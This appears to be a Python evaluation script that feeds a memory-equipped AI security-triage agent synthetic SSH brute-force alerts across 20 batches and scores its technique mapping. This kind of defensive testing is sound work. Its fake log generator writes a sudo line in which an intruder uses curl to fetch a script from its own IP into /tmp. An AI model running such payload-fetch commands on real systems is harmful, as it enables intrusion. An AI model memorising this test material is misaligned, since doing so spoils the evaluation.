"""Week 9 stream eval: does the pipeline get better over a sequence of batches, with memory carried forward?

The Week 8 suite is saturated and starts every setup with an empty store, so it can't show learning. This runs an
ordered stream of 20 daily batches (60 alerts) through 05's pipeline with one store kept across them, and house rules
the model can't know at the start. A scripted analyst answers the gate from them; the agent sees only decisions/notes.

    scanner  203.0.113.192/28 is the pentest vendor's scanner (batches 1-12: benign, the analyst rejects its blocks).
             From batch 13 the contract has ended: the same range is attacker activity and the analyst approves
             (unlearning: how soon does the old lesson stop?).
    partner  198.51.100.150 is a partner's sync job failing every few nights on a broken credential: benign, rejected.
    mistake  198.51.100.66 is a real attacker the analyst wrongly rejects once ("our new monitoring host"); it comes
             back with failed logins only (bad feedback: is the agent fooled?), then with a successful login and a
             download (more than any note covers: it must be mapped).
    attacks  fresh attackers throughout, plus one repeat attacker, so "map nothing" scores badly.

In the logs, a scanner or partner burst is identical in kind to an attacker's (failed passwords from one external IP),
so the sweep rates them HIGH and the gate proposes them. Scored in code per alert: benign (scanner before the change,
partner) is right with `TECHNIQUES: none`; an attack is right if the T1110 family is mapped.

Versions (all TRIAGE=single):
    none     05's memory, a fresh store every batch: nothing carries over (L0 across batches)
    05       05's memory kept across batches: past reports only (L2); the analyst's decisions are lost
    05b      05b's split memory kept across batches, with the gate's outcomes and the trust rule (L3); since item 7b an
             IP needs two rejections to be exempt (item 6 measured one)
    ceiling  05b with the house rules planted as global rules, updated on the day the contract ends
    05b-L4   05b with facts (Week 9 item 7, L4): a learn node proposes range facts from decisions; the analyst promotes
             one that has >=2 independent outcomes if the house rules say it's true; an approval in range revokes it
             (whole range or this IP only: the analyst's choice) and, since item 7b, ends the per-IP notes inside it
    05b-L4-one     item 7's plain L4: one rejection exempts an IP (no bad-feedback defence)
    05b-L4-expiry  05b-L4 plus notes that expire after split.NOTE_DAYS days

Tags: scanner first / repeat / retention (last seen among the first sightings, back in the late returns, 5+ batches
later in every order) / transfer (a new IP in the range: per-IP memory can't
help, a rule could) / after change, first (the IP's first alert after the contract ended) / after change, corrected
(after the analyst approved it once since); partner first / repeat; bad feedback wrongly rejected / plain repeat /
escalated.

Run:        uv run python 09-stream-eval/stream.py [--versions none,05,05b,ceiling] [--batches 20]   (model calls)
            L4: --versions 05b,05b-L4,05b-L4-one,05b-L4-expiry --seeds 1,2,3,4,5
            one-store ablation: --versions 05b-no-log,05b-no-state,05b-no-outcomes --seeds 1,2,3,4,5
Self-check: uv run python 09-stream-eval/stream.py --selfcheck
"""
import os
import sys
from pathlib import Path

# untraced by default (the LangSmith monthly limit; user-approved 2026-12-29): set before agent.py loads .env, which
# doesn't override. LANGSMITH_TRACING=true on the command line traces again. stream2.py imports this module first.
os.environ.setdefault("LANGSMITH_TRACING", "false")
ROOT = Path(__file__).resolve().parent.parent
sys.path[:0] = [str(ROOT / "05-multi-agent"), str(ROOT / "05b-memory-split")]

import argparse  # noqa: E402
import asyncio  # noqa: E402
import ipaddress  # noqa: E402
import json  # noqa: E402
import random  # noqa: E402
import re  # noqa: E402
import shutil  # noqa: E402
import tempfile  # noqa: E402
import uuid  # noqa: E402
from collections import Counter, defaultdict  # noqa: E402
from datetime import UTC, datetime  # noqa: E402

import anthropic  # noqa: E402
from langgraph.checkpoint.memory import InMemorySaver  # noqa: E402
from langgraph.store.memory import InMemoryStore  # noqa: E402
from langgraph.types import Command  # noqa: E402

from agent import MCP_SERVERS, MODEL, UNVERIFIED  # noqa: E402
from agents_lab.blocklist import blocked  # noqa: E402
from eval import CONCURRENCY, cited, families_found, usage, usd  # noqa: E402
from memory import INCIDENTS, Context  # noqa: E402
from split import NOTE_DAYS, SPLIT, Policy, all_facts, rules_ns, split_memory, trusted_facts  # noqa: E402
from correlate import ModelCallCap  # noqa: E402

DATA = ROOT / "03-MCP" / "data"
RESULTS = Path(__file__).parent / "results"  # gitignored: one JSON per run
SCANNERS = ipaddress.ip_network("203.0.113.192/28")
PARTNER = "198.51.100.150"  # a partner's nightly sync job with a broken credential: benign, every few nights
BAD = "198.51.100.66"  # a real attacker the analyst wrongly lets through once (bad feedback)
REPEAT_ATTACKER = "198.51.100.30"
CHANGE = 13  # from this batch on the scanner contract has ended: the same range is now blocked (unlearning)

HOUSE_RULE = ("203.0.113.192/28 is our pentest vendor's vulnerability scanner: SSH login failures from it are "
              "authorized testing, not attacker activity.")
PARTNER_RULE = (f"{PARTNER} is our partner's nightly sync job, failing on a broken credential: its SSH login failures "
                "are known and not attacker activity.")
CHANGED_RULE = ("Since 2026-12-12 the pentest vendor's contract has ended: 203.0.113.192/28 is no longer authorized, "
                "and SSH login failures from it are attacker activity.")
# the note names the behaviour: "authorized scanner" alone was read as covering scanning but not password guessing
NOTE = ("reject: authorized scanner, our pentest vendor (203.0.113.192/28); its SSH login failures are authorized "
        "testing, not an attack")
PARTNER_NOTE = "reject: partner's nightly sync job with a broken credential; known, not an attack"
CONTRACT_NOTE = "approve: the pentest vendor's contract ended 2026-12-12; this range is no longer authorized"
WRONG_NOTE = "reject: our new monitoring host, expected"  # the analyst's mistake: it's an attacker
# the report brings up the house knowledge: the lesson reached the agent, whatever it then mapped
NOTED = re.compile(r"192/28|pentest|authori[sz]ed (?:scan|test)|partner|sync job|monitoring host|contract", re.I)

# seed 0 is this order; other seeds shuffle it within SEGMENTS (stream_schedule)
# s<n> scanner 203.0.113.<n>; a fresh attacker; A repeat attacker; p partner; B bad-feedback attacker (failed logins
# only), B+ the same IP back with a successful login and a download (more than any note could cover)
SCHEDULE = [
    "s200 a A", "s201 a s202", "s201 a p", "a a a", "s201 a p", "a B a",
    "s201 A p", "s205 a a", "a s206 p", "s205 s201 a", "s202 a p", "s200 B a",
    # batch 13 on: the contract has ended (CHANGE)
    "s201 a p", "s202 a a", "s201 a A", "a s200 p", "B+ a a", "s202 a a", "s200 a p", "s205 a a",
]
# batches shuffled only within these: first sightings | lessons, transfer, the wrong rejection | the late returns
# (retention: 25+ alerts after first sight, and the wrong rejection's repeat) | after the contract ended. So a lesson
# always comes before its transfer, repeat, retention and change cases, whatever the seed.
SEGMENTS = [(0, 5), (5, 10), (10, CHANGE - 1), (CHANGE - 1, 20)]
USERS = ["root", "admin", "oracle", "test", "ubuntu"]
HOSTS = ["web01", "web02", "db01"]


def stream_schedule(seed: int = 0) -> list[str]:
    """The batches in stream order: SCHEDULE for seed 0; otherwise shuffled within each segment, alerts too."""
    if seed == 0:
        return list(SCHEDULE)
    rng, out = random.Random(seed), []
    for lo, hi in SEGMENTS:
        part = [rng.sample(line.split(), len(line.split())) for line in SCHEDULE[lo:hi]]
        rng.shuffle(part)
        out += [" ".join(p) for p in part]
    return out


def stream(batches: int = len(SCHEDULE), seed: int = 0) -> list[list[dict]]:
    """The alerts per batch, with what's true about each one (`truth`: benign or attack) and its tag."""
    fresh, seen, out, n = iter(i for i in range(20, 254) if f"198.51.100.{i}" not in {REPEAT_ATTACKER, PARTNER, BAD}), \
        {}, [], 0
    approved_after = set()  # scanner IPs the analyst has approved since the change: the old lesson was corrected
    first_n = sum(len(x.split()) for x in SCHEDULE[:SEGMENTS[0][1]])  # alerts in the first-sightings segment
    for b, line in enumerate(stream_schedule(seed)[:batches]):
        batch, phase2 = [], b + 1 >= CHANGE
        for i, tok in enumerate(line.split()):
            ip = {"a": None, "A": REPEAT_ATTACKER, "p": PARTNER, "B": BAD, "B+": BAD}.get(tok) or \
                (f"198.51.100.{next(fresh)}" if tok == "a" else f"203.0.113.{tok[1:]}")
            last = seen.get(ip)
            if ipaddress.ip_address(ip) in SCANNERS:
                kind, truth = "scanner", "attack" if phase2 else "benign"
                if phase2:
                    tag = "after change, corrected" if ip in approved_after else "after change, first"
                    approved_after.add(ip)  # the analyst approves it at this batch's gate
                else:
                    # a new IP in the range after the first-sightings segment: the range has been explained by then
                    tag = ("first" if b < SEGMENTS[1][0] else "transfer") if last is None else \
                          "retention" if b >= SEGMENTS[2][0] and last < first_n else "repeat"
            elif ip == PARTNER:
                kind, truth, tag = "partner", "benign", "first" if last is None else "repeat"
            elif ip == BAD:
                kind, truth = "bad feedback", "attack"
                tag = "wrongly rejected" if last is None else "escalated" if tok == "B+" else "plain repeat"
            else:
                kind, truth, tag = "attacker", "attack", "first" if last is None else "repeat"
            day, hour, host = f"2026-12-{b + 1:02d}", 2 + 3 * i, HOSTS[(b + i) % 3]
            what = "repeated failed SSH logins followed by a successful login" if tok == "B+" else \
                "repeated failed SSH logins"
            batch.append({"batch": b + 1, "n": n, "seed": seed, "ip": ip, "kind": kind, "truth": truth, "tag": tag, "tok": tok,
                          "host": host, "day": day, "hour": hour,
                          "alert": f"SIEM alert {day} {hour:02d}:06Z: {what} on {host} from {ip}. Please investigate."})
            seen[ip], n = n, n + 1
        out.append(batch)
    return out


def day_log(batch: list[dict]) -> str:
    """The day's log: a deploy login (routine noise), then per alert five failed passwords a minute apart.
    The partner fails five times on its one service account; B+ fails three times, gets in and fetches a script."""
    lines = [f"{batch[0]['day']}T01:14:40Z host=web01 sshd[2240]: Accepted publickey for deploy from 10.0.4.12 "
             f"port 40022 ssh2"]
    for a in batch:
        t, pid = f"{a['day']}T{a['hour']:02d}", 3100 + a["n"]
        users = ["svc_sync"] * 5 if a["kind"] == "partner" else USERS[:3] if a["tok"] == "B+" else USERS
        for k, user in enumerate(users):
            lines.append(f"{t}:0{k}:{11 + k * 3}Z host={a['host']} sshd[{pid}]: Failed password for {user} from "
                         f"{a['ip']} port {51100 + k * 14} ssh2")
        if a["tok"] == "B+":
            lines += [f"{t}:04:02Z host={a['host']} sshd[{pid}]: Accepted password for admin from {a['ip']} port 51190 ssh2",
                      f"{t}:05:30Z host={a['host']} sudo: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; "
                      f"COMMAND=/usr/bin/curl -s -o /tmp/u.sh http://{a['ip']}/u.sh"]
    return "\n".join(lines) + "\n"


def analyst(proposals: list[dict], batch: list[dict], held: list[dict] = (), facts: list[dict] = (),
            revokes: list[dict] = (), reconfirm: list[dict] = ()) -> dict | str:
    """The gate's answer from the house rules the agent can't see. One deliberate mistake: BAD, on the batch where it
    first appears (wherever the seed put it). Held IPs (05b, item 6) need no answer: the analyst speaks up only to end
    an exemption (the scanner contract), and keeps trusting their own earlier decisions otherwise, mistake included.
    Facts offered for promotion (L4): approved only if the range lies inside a house rule's range still in force.
    An approval that would revoke a fact (item 7b) asks its scope: the whole range once the contract has ended (the
    house rule changed for the range), this IP only otherwise (the range is still authorized)."""
    number = batch[0]["batch"]
    mistake = any(a["ip"] == BAD and a["tag"] == "wrongly rejected" for a in batch)

    def answer(ip):
        if ipaddress.ip_address(ip) in SCANNERS:
            return CONTRACT_NOTE if number >= CHANGE else NOTE
        if ip == PARTNER:
            return PARTNER_NOTE
        return WRONG_NOTE if ip == BAD and mistake else "approve"
    got = {p["ip"]: answer(p["ip"]) for p in proposals}
    got |= {h["ip"]: CONTRACT_NOTE for h in held if number >= CHANGE and ipaddress.ip_address(h["ip"]) in SCANNERS}
    got |= {f["id"]: "approve" if number < CHANGE and ipaddress.ip_network(f["scope"]).subnet_of(SCANNERS)
            else "reject: not a range we know to be authorized" for f in facts}
    # item 8: "is this fact still valid?": yes while the house rule behind it is in force
    got |= {f"valid {f['id']}": "approve" if number < CHANGE and ipaddress.ip_network(f["scope"]).subnet_of(SCANNERS)
            else "reject: no longer a range we know to be authorized" for f in reconfirm}
    got |= {f"scope {r['ip']}": "range" if number >= CHANGE and ipaddress.ip_address(r["ip"]) in SCANNERS else "ip"
            for r in revokes if str(got.get(r["ip"], "")).startswith("approve")}
    return got or "no answers"  # not {}: Command(resume={}) doesn't resume


def correct(a: dict, report: str) -> bool:
    """Benign (scanner before the change, partner): `TECHNIQUES: none`. Attack: the T1110 family is mapped."""
    ids = cited(report)
    if ids is None or UNVERIFIED in report:
        return False  # no TECHNIQUES line, or (item 7b) a "none" that rested on a cut citation: count it wrong
    return ids == set() if a["truth"] == "benign" else bool(families_found(ids, {"T1110"}))


def ceiling_rules(batch: int) -> dict[str, str]:
    """The house rules as the ceiling version holds them on a given batch (it gets the contract change on time)."""
    return {"house-scanner": CHANGED_RULE if batch >= CHANGE else HOUSE_RULE, "house-partner": PARTNER_RULE}


# one-store ablation: 05b with one store hidden from the lookup (still written). 05b writes no rules yet, so there's
# no "no rules" version: it would equal 05b.
ABLATIONS = {f"05b-no-{s}": split_memory(frozenset({s})) for s in ("log", "state", "outcomes")}
# item 7: L4 facts, alone and with each bad-feedback defence
L4 = {"05b-L4": split_memory(policy=Policy(l4=True)),
      "05b-L4-one": split_memory(policy=Policy(l4=True, rejections=1)),
      "05b-L4-expiry": split_memory(policy=Policy(l4=True, note_days=NOTE_DAYS))}
VERSIONS = ["none", "05", "05b", "ceiling", *ABLATIONS, *L4]


async def run_version(version: str, batches: list[list[dict]], facts_out: dict | None = None, world=None) -> list[dict]:
    """`facts_out`: filled with the version's facts at the end of the stream (L4), so they can be planted elsewhere.
    `world`: the module that supplies the stream's day_log, analyst, correct, ceiling_rules and NOTED (this one by
    default; stream2.py has its own)."""
    w = world or sys.modules[__name__]
    memory = INCIDENTS if version in ("none", "05") else SPLIT if version in ("05b", "ceiling") else \
        {**ABLATIONS, **L4}[version]
    tenant, blocklist = f"week9-{version}-{uuid.uuid4().hex[:6]}", Path(tempfile.mkdtemp()) / "blocklist.txt"
    blocklist.touch()  # empty temp file: the real blocklist is never touched
    store, rows, total = InMemoryStore(), [], Counter()
    for batch in batches:
        if version == "ceiling":  # the house rules as of this batch, planted as global rules
            for key, text in w.ceiling_rules(batch[0]["batch"]).items():
                await store.aput(rules_ns(tenant), key, {"text": text, "sources": ["house"], "ips": [],
                                                         "updated_at": f"{batch[0]['day']}T00:00:00+00:00"})
        if version == "none":
            store = InMemoryStore()
        before = blocked(blocklist)  # gate-level scoring: an attacker blocked earlier needs no new proposal
        start = f"{batch[0]['day']}T23:00:00+00:00"  # L4: which alerts a trusted fact covered when the batch began
        covered = {a["ip"] for a in batch if await trusted_facts(store, tenant, a["ip"], start)}
        data = Path(tempfile.mkdtemp(prefix="week9-data-"))
        for name in ("ip_intel.json", "runbook.md"):
            shutil.copy(DATA / name, data / name)
        (data / "sample.log").write_text(w.day_log(batch))
        servers = {"ops": {**MCP_SERVERS["ops"], "env": {"OPS_DATA": str(data)}}}
        config = {"tags": ["week9", "stream", version], "max_concurrency": CONCURRENCY,
                  "metadata": {"version": version, "batch": batch[0]["batch"], "model": MODEL},
                  "configurable": {"thread_id": f"{tenant}-b{batch[0]['batch']}"}}
        # the batch's day as the run's clock: memory records (and what the lookup shows) carry stream time
        context = Context(tenant=tenant, blocklist=str(blocklist), now=f"{batch[0]['day']}T23:00:00+00:00")
        from pipeline import pipeline  # imported late: pipeline reads TRIAGE at import
        async def one_batch():
            async with pipeline(store, InMemorySaver(), servers, memory) as graph:
                state = await graph.ainvoke({"alerts": [a["alert"] for a in batch]}, config, context=context)
                paused = state.get("__interrupt__")
                proposed = paused[0].value["proposals"] if paused else []
                held = paused[0].value.get("held", []) if paused else []
                offered = paused[0].value.get("facts", []) if paused else []
                revokes = paused[0].value.get("revokes", []) if paused else []
                due = paused[0].value.get("reconfirm", []) if paused else []
                if paused:
                    answer = w.analyst(proposed, batch, held, offered, revokes, due)
                    state = await graph.ainvoke(Command(resume=answer), config, context=context)
            return state, proposed, held
        try:
            state, proposed, held = await rerun_on_outage(
                one_batch, label=f"seed {batch[0]['seed']} {version} batch {batch[0]['batch']:2}")
        except Exception as e:  # a capped agent (correlate.ModelCallCap): this batch failed, the stream goes on
            if not capped(e):
                raise
            # as in production: no reports, no gate, nothing remembered; every alert scores wrong and an attack counts
            # as not offered. Its cost isn't counted (the state is lost); the model-call cap bounds it.
            print(f"  seed {batch[0]['seed']} {version} batch {batch[0]['batch']:2}: FAILED ({e})"[:200], flush=True)
            rows.extend({**a, "version": version, "correct": False, "noted": False, "cited": [], "proposed": False,
                         "held": False, "blocked_before": a["ip"] in before, "approved": False, "report": "",
                         "covered": a["ip"] in covered, "failed": True} for a in batch)
            continue
        finally:
            shutil.rmtree(data)
        triaged = sorted(state["triaged"], key=lambda t: t["index"])
        total += usage(state["sweep_messages"]) + sum((usage(t["messages"]) for t in triaged), Counter())
        for a, t in zip(batch, triaged):
            report = t["messages"][-1].text
            rows.append({**a, "version": version, "correct": w.correct(a, report), "noted": bool(w.NOTED.search(report)),
                         "cited": sorted(cited(report) or []), "proposed": a["ip"] in {p["ip"] for p in proposed},
                         "held": a["ip"] in {h["ip"] for h in held}, "blocked_before": a["ip"] in before,
                         "approved": a["ip"] in {p["ip"] for p in state.get("approved_blocks") or []},
                         "covered": a["ip"] in covered, "report": report, "capped": bool(state.get("capped")),
                         "sweep": sweep_view(state, a["ip"]),
                         "fact_actions": [x for x in state.get("actions", []) if x.startswith("Fact")]})
        ok = sum(r["correct"] for r in rows[-len(batch):])
        print(f"  seed {batch[0]['seed']} {version} batch {batch[0]['batch']:2}: {ok}/{len(batch)} right, "
              f"proposed {len(proposed)}", flush=True)
    if facts_out is not None:
        facts_out[f"{version} seed {batches[0][0]['seed']}"] = [
            {k: v for k, v in f.value.items() if k != "history"} | {"versions": len(f.value["history"]) + 1}
            for f in await all_facts(store, tenant)]
    cost = usd(total, MODEL)
    print(f"  seed {batches[0][0]['seed']} {version}: ≈ ${cost:.4f}" if cost is not None else "", flush=True)
    return [{**r, "cost": cost} for r in rows]


def sweep_view(state: dict, ip: str) -> list[dict]:
    """The sweep's incidents for one IP (item 7b, item 8): severity, what code found covering it, the sweep's yes/no
    ("does today's activity go beyond it?"), and whether it was held."""
    cover, beyond, held = state.get("cover") or {}, state.get("beyond") or {}, state.get("held") or {}
    return [{"severity": i.severity, "covered_by": (cover.get(ip) or {}).get("by", ""),
             "beyond": beyond.get(ip, ""), "held": ip in held}
            for i in state.get("incidents") or [] if i.ip == ip]


def hold_funnel(rows: list[dict]) -> tuple[int, int, int, int, int]:
    """Benign alerts: (total, swept, code found a cover, the sweep said "no" (only that), held). Rows from item 7b
    (quote-based) have no covered_by and count as not covered."""
    benign = [r for r in rows if r["truth"] == "benign" and "sweep" in r]
    return (len(benign), sum(bool(r["sweep"]) for r in benign),
            sum(any(i.get("covered_by") for i in r["sweep"]) for r in benign),
            sum(any(i.get("beyond") == "no" for i in r["sweep"]) for r in benign),
            sum(any(i.get("held", i.get("hold_accepted", False)) for i in r["sweep"]) for r in benign))


def summary(rows: list[dict]) -> dict[str, str]:
    """Per version, in each group the stream was built to measure: right / total, and how many reports noted the
    house knowledge (the lesson reached the report, whether or not the mapping followed it)."""
    groups, noted = defaultdict(list), defaultdict(int)
    for r in rows:
        key = "attacker (all)" if r["kind"] == "attacker" else f"{r['kind']}: {r['tag']}"
        groups[key].append(r["correct"])
        noted[key] += r.get("noted", False)
        if r["kind"] == "attacker" and r["tag"] == "repeat":
            groups["attacker: repeat"].append(r["correct"])
    return {k: f"{sum(v)}/{len(v)} n{noted[k]}" if k in noted else f"{sum(v)}/{len(v)}"
            for k, v in sorted(groups.items())}


def group_of(r: dict) -> str:
    return "attacker (all)" if r["kind"] == "attacker" else f"{r['kind']}: {r['tag']}"


# Whole-batch reruns after a connection error outlasts the nodes' own retries (agent.OUTAGE_RETRY, ≈ 2.5 min):
# 2026-12-28, a DNS outage stopped a stream run. Safe to rerun: a connection error comes from a model call, in the
# triage or sweep nodes, which run before anything is remembered or blocked; the batch's paid calls are made again.
OUTAGE_WAITS = (300, 600)  # s: with the node retries, a batch survives ≈ 20 min of outage


def caught(e: BaseException, kind: type[BaseException]) -> bool:
    """`e` is a `kind`, bare or inside the ExceptionGroup the MCP session's task group wraps errors in."""
    return isinstance(e, kind) or (isinstance(e, BaseExceptionGroup) and e.subgroup(kind) is not None)


async def rerun_on_outage(run, waits=OUTAGE_WAITS, label: str = "", sleep=asyncio.sleep):
    """`await run()`; after a connection error (bare or wrapped), wait and run it again, once per entry in `waits`.
    Any other error, or a connection error after the last wait, is raised."""
    for wait in (*waits, None):
        try:
            return await run()
        except Exception as e:
            if wait is None or not caught(e, anthropic.APIConnectionError):
                raise
            print(f"  {label}: connection lost, rerunning in {wait} s", flush=True)
            await sleep(wait)


def capped(e: BaseException) -> bool:
    """A ModelCallCap, bare or wrapped (2026-12-28: one capped sweep cancelled the whole run, because a plain
    `except RuntimeError` never saw it)."""
    return caught(e, ModelCallCap)


def gate_ok(r: dict) -> bool:
    """Gate-level scoring (item 6): an attack must be proposed or already blocked; a benign IP should not be asked
    about (held, or no HIGH incident). Rows from before item 6 have no "held": they count as not held."""
    if r["truth"] == "attack":
        return r.get("proposed", False) or r.get("blocked_before", False) or r.get("approved", False)
    return not r.get("proposed", False)


def arrived_held(r: dict) -> bool:
    """Item 8: an attack that reached the analyst only in the held list (no answer needed there): scored apart from
    attacks not offered at all, since an analyst who skips the held list lets it through."""
    return r["truth"] == "attack" and r.get("held", False) and not r.get("proposed", False) \
        and not r.get("blocked_before", False)


def not_offered(r: dict) -> bool:
    return r["truth"] == "attack" and not gate_ok(r) and not arrived_held(r)


def house_accuracy(rows: list[dict]) -> float | None:
    house = [r["correct"] for r in rows if r["kind"] != "attacker"]
    return sum(house) / len(house) if house else None


def learning(rows: list[dict]) -> float | None:
    """Accuracy on the last third of the house alerts whose truth never changes (scanners before the contract change,
    the partner) minus the first third. Attackers are left out (every version gets them right); so are the after-change
    and bad-feedback alerts: their truth is "attack", which a memoryless version gets right, and they sit late, so
    counting them gave no memory a +0.64 "learning" in the first full run."""
    house = sorted((r for r in rows if r["kind"] in ("scanner", "partner") and not r["tag"].startswith("after change")),
                   key=lambda r: r["n"])
    k = len(house) // 3
    if not k:
        return None
    return sum(r["correct"] for r in house[-k:]) / k - sum(r["correct"] for r in house[:k]) / k


def spread_table(rows: list[dict], versions: list[str], seeds: list[int]) -> list[str]:
    """Per version, summed over streams: right/total per group with the per-stream range of the fraction; then house
    accuracy and learning, averaged and per stream."""
    per = {(v, sd): [r for r in rows if r["version"] == v and r["seed"] == sd] for v in versions for sd in seeds}
    out = [f"{'summed over %d stream(s)' % len(seeds):34}" + "".join(f"{v:>20}" for v in versions)]
    for g in sorted({group_of(r) for r in rows}):
        cells = []
        for v in versions:
            sel = [[r["correct"] for r in per[v, sd] if group_of(r) == g] for sd in seeds]
            fr = [sum(x) / len(x) for x in sel if x]
            cells.append(f"{sum(map(sum, sel))}/{sum(map(len, sel))}"
                         + (f" [{min(fr):.0%}-{max(fr):.0%}]" if len(fr) > 1 else ""))
        out.append(f"{g:34}" + "".join(f"{c:>20}" for c in cells))
    covered = {v: sum(r.get("covered", False) for sd in seeds for r in per[v, sd]) for v in versions}
    if any(covered.values()):  # L4: how much of the stream a trusted fact spoke for
        out.append(f"{'alerts covered by a trusted fact':34}" + "".join(f"{covered[v]:>20}" for v in versions))
    funnel = {v: hold_funnel([r for sd in seeds for r in per[v, sd]]) for v in versions}
    if any(f[0] for f in funnel.values()):  # item 7b: where benign holds are lost, sweep or code
        out.append(f"{'benign: swept/covered/no/held':34}"
                   + "".join(f"{f'{f[1]}/{f[2]}/{f[3]}/{f[4]} of {f[0]}':>20}" for f in funnel.values()))
    capped_n = {v: sum(r.get("capped", False) for sd in seeds for r in per[v, sd]) for v in versions}
    if any(capped_n.values()):  # item 7b: a capped agent's batch went to the analyst unfiltered
        out.append(f"{'alerts in capped batches':34}" + "".join(f"{capped_n[v]:>20}" for v in versions))
    failed = {v: sum(r.get("failed", False) for sd in seeds for r in per[v, sd]) for v in versions}
    if any(failed.values()):  # failed batches score every alert wrong; say how many, so a low cell can be read
        out.append(f"{'alerts in failed batches':34}" + "".join(f"{failed[v]:>20}" for v in versions))
    # gate level, summed over streams: the safety number (attacks that never reached the analyst) and the load
    for name, keep, bad_if in [("gate: attacks not offered (must be 0)", lambda r: r["truth"] == "attack", not_offered),
                               ("gate: attacks arrived held", lambda r: r["truth"] == "attack", arrived_held),
                               ("gate: benign asked about", lambda r: r["truth"] == "benign",
                                lambda r: not gate_ok(r))]:
        sel = {v: [r for sd in seeds for r in per[v, sd] if keep(r)] for v in versions}
        bad = {v: [r for r in sel[v] if bad_if(r)] for v in versions}
        cells = [f"{len(bad[v])}/{len(sel[v])}" + (f" ({sum(r.get('approved', False) for r in bad[v])} approved)"
                                                   if bad_if is arrived_held and bad[v] else "") for v in versions]
        out.append(f"{name:34}" + "".join(f"{c:>20}" for c in cells))
    for name, fn, fmt in [("house accuracy", house_accuracy, "{:.0%}"),
                          ("learning (last - first third)", learning, "{:+.2f}")]:
        vals = {v: [fn(per[v, sd]) for sd in seeds] for v in versions}

        def cell(xs):
            xs = [x for x in xs if x is not None]
            return fmt.format(sum(xs) / len(xs)) if xs else "-"
        out.append(f"{name + ', mean':34}" + "".join(f"{cell(vals[v]):>20}" for v in versions))
        for i, sd in enumerate(seeds):
            out.append(f"{'  stream %d' % sd:34}" + "".join(f"{cell([vals[v][i]]):>20}" for v in versions))
    return out


async def main(versions: list[str], n_batches: int, seeds: list[int], jobs: int, world=None) -> None:
    w = world or sys.modules[__name__]
    RESULTS.mkdir(exist_ok=True)
    out = RESULTS / f"{datetime.now(UTC):%Y%m%dT%H%M%S}-{getattr(w, 'NAME', 'stream')}-{MODEL}.json"
    rows, gate, facts = [], asyncio.Semaphore(jobs), {}

    async def one(v, sd):
        async with gate:
            got = await run_version(v, w.stream(n_batches, sd), facts, w)
        rows.extend(got)  # saved after every stream x version: a crash or a sleeping machine keeps what finished
        out.write_text(json.dumps({"model": MODEL, "batches": n_batches, "seeds": seeds, "rows": rows,
                                   "facts": facts}, indent=1))
    for sd in seeds:  # the versions of one stream run side by side, streams one after another
        await asyncio.gather(*(one(v, sd) for v in versions))
    for line in spread_table(rows, versions, seeds):
        print(line)
    cost = sum({(r["version"], r["seed"]): r["cost"] or 0 for r in rows}.values())
    print(f"\ntotal ≈ ${cost:.4f}   rows: {out.relative_to(ROOT)}")


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--versions", default="none,05,05b,ceiling")
    parser.add_argument("--batches", type=int, default=len(SCHEDULE))
    parser.add_argument("--seeds", default="0", help="comma-separated; 0 is the hand-written order, e.g. 1,2,3,4,5")
    parser.add_argument("--jobs", type=int, default=4, help="stream x version runs at once")
    parser.add_argument("--selfcheck", action="store_true")
    args = parser.parse_args()
    if not args.selfcheck:
        bad = set(args.versions.split(",")) - set(VERSIONS)
        assert not bad, f"unknown versions: {bad}"
        asyncio.run(main(args.versions.split(","), args.batches, [int(x) for x in args.seeds.split(",")], args.jobs))
        sys.exit()

    s = stream()
    flat = [a for b in s for a in b]
    tags = Counter((a["kind"], a["tag"]) for a in flat)
    print(len(flat), "alerts", dict(tags))
    assert len(s) == 20 and len({a["n"] for a in flat}) == len(flat) == 60
    assert tags[("scanner", "transfer")] == 2 and tags[("scanner", "retention")] == 2, tags
    assert tags[("scanner", "repeat")] == 5, tags
    assert tags[("scanner", "after change, first")] == 4 and tags[("scanner", "after change, corrected")] == 3, tags
    assert tags[("partner", "first")] == 1 and tags[("partner", "repeat")] >= 6, tags
    assert [a["tag"] for a in flat if a["ip"] == BAD] == ["wrongly rejected", "plain repeat", "escalated"]
    assert all(a["truth"] == "attack" for a in flat if a["batch"] >= CHANGE and a["kind"] == "scanner")
    assert all(a["truth"] == "benign" for a in flat if a["kind"] == "partner")
    assert all(ipaddress.ip_address(a["ip"]) not in SCANNERS for a in flat if a["kind"] == "attacker")
    log = day_log(s[0])
    assert log.count("Failed password") == 15 and "203.0.113.200" in log and log.count("\n") == 16
    esc = day_log(next(b for b in s if any(a["tok"] == "B+" for a in b)))
    assert "Accepted password for admin from 198.51.100.66" in esc and "COMMAND=/usr/bin/curl" in esc
    assert day_log([next(a for a in flat if a["kind"] == "partner")]).count("svc_sync") == 5
    first_bad = next(b for b in s if any(a["ip"] == BAD for a in b))
    assert analyst([{"ip": "203.0.113.205"}, {"ip": "198.51.100.21"}, {"ip": PARTNER}, {"ip": BAD}], first_bad) == \
        {"203.0.113.205": NOTE, "198.51.100.21": "approve", PARTNER: PARTNER_NOTE, BAD: WRONG_NOTE}
    assert analyst([{"ip": "203.0.113.200"}, {"ip": BAD}], s[CHANGE - 1]) == {"203.0.113.200": CONTRACT_NOTE,
                                                                             BAD: "approve"}
    # shuffled streams: the same alerts, reordered only within segments, so every lesson precedes its tests
    assert stream_schedule(0) == SCHEDULE and stream_schedule(1) == stream_schedule(1) != stream_schedule(2)
    for sd in range(1, 6):
        f = [a for b in stream(seed=sd) for a in b]
        assert sorted(a["tok"] for a in f) == sorted(a["tok"] for a in flat) and len(f) == 60
        for lo, hi in SEGMENTS:
            assert sorted(sorted(x.split()) for x in stream_schedule(sd)[lo:hi]) == \
                sorted(sorted(x.split()) for x in SCHEDULE[lo:hi])
        t2 = Counter((a["kind"], a["tag"]) for a in f)
        assert t2[("scanner", "transfer")] == 2 and t2[("scanner", "after change, first")] == 4, (sd, t2)
        assert t2[("scanner", "retention")] == 2 and t2[("partner", "repeat")] == 7, (sd, t2)
        assert [a["tag"] for a in f if a["ip"] == BAD] == ["wrongly rejected", "plain repeat", "escalated"], sd
        print(f"  seed {sd}: retention {t2[('scanner', 'retention')]}, repeat {t2[('scanner', 'repeat')]}")
    fake = [{**a, "version": "v", "correct": a["kind"] != "attacker" and a["batch"] > 10} for a in flat]
    assert learning(fake) > 0.5 and learning([]) is None
    memoryless = [{**a, "version": "v", "correct": a["truth"] == "attack"} for a in flat]
    assert learning(memoryless) == 0  # changed truth late in the stream must not look like learning
    assert any("learning" in line for line in spread_table(fake, ["v"], [0]))
    from gate import decide
    assert all(m.tool.name == "search_past_incidents" and m.system == SPLIT.system for m in ABLATIONS.values())
